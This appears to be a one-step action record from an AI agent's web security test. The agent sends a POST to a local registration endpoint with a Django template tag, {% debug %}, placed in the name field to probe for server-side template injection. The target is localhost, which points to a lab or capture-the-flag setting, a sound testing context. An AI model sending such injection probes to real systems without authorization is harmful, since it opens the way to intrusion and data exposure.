# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 提交含{%debug%}标签的name字段到step1并跟随重定向至step2获取session，验证模板标签是否被解析","directly_call_identifier":"step1_submit_debug_tag_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=VpgZnr7HcHw3n00Tx3VseI4x72bX1D1k","https":"auto","keyword":"csrfmiddlewaretoken","method":"POST","post-params":"csrfmiddlewaretoken=8LDavAAdgeMSBMTvBlxYH4Dw0ljbDEHXT0JZIRxKiL8LOCJeYeigLCxTXdkYu7y7\u0026name={% debug %}\u0026password=SecurePass123!","redirect-times":1,"regexp-match":"csrfmiddlewaretoken|sessionid","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32790/accounts/register/step1/"}}
```

